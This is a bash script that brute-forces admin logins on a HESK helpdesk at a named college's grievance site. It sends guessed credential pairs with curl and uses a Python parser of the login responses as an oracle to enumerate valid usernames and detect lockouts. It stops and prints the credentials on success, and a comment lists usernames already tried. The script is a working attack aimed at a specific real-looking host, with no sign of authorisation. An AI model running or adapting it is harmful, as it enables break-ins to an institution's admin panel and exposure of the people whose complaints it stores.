#!/bin/bash
# HESK admin credential brute-force — reads the login oracle
cd /home/noor/PVG
UA="Mozilla/5.0 (X11; Linux x86_64) Chrome/125"
J=recon/hesk_bf_jar.txt
# Tested NO_USER so far: admin pvgcoet pvgcoe webmaster helpdesk grievance office
ATTEMPTS=(
  "principal|Principal@123"
  "sysadmin|sysadmin123"
  "administrator|Admin@123"
  "it|it123"
  "support|Support@123"
)
for a in "${ATTEMPTS[@]}"; do
  user="${a%%|*}"; pass="${a##*|}"
  rm -f $J
  resp=$(curl -skL -m 15 -A "$UA" -c $J -b $J \
    --data-urlencode "user=$user" --data-urlencode "pass=$pass" \
    -d "remember_user=NOTHANKS&a=do_login&HESK_PATH=../" \
    "https://grievance.pvgcoet.ac.in/admin/index.php")
  verdict=$(echo "$resp" | python3 -c "
import re,sys
h=sys.stdin.read()
b=re.sub(r'<script[\s\S]*?</script>','',h); b=re.sub(r'<[^>]+>',' ',b); b=re.sub(r'\s+',' ',b)
if 'locked out' in b.lower(): print('LOCKED')
elif re.search(r'dashboard|new ticket|system status|logout|log out|reports|tickets', b, re.I) and 'please log in' not in b.lower(): print('SUCCESS')
elif re.search(r'wrong password|incorrect password', b, re.I): print('USER_EXISTS(password_wrong)')
elif re.search(r'wrong username', b, re.I): print('NO_USER')
elif re.search(r'error', b, re.I): print('ERROR:'+b[:80])
else: print('UNKNOWN:'+b[:80])")
  echo "[$user / $pass] => $verdict"
  if [[ "$verdict" == "SUCCESS" ]]; then echo ">>> ADMIN ACCESS: $user / $pass"; break; fi
  sleep 2
done
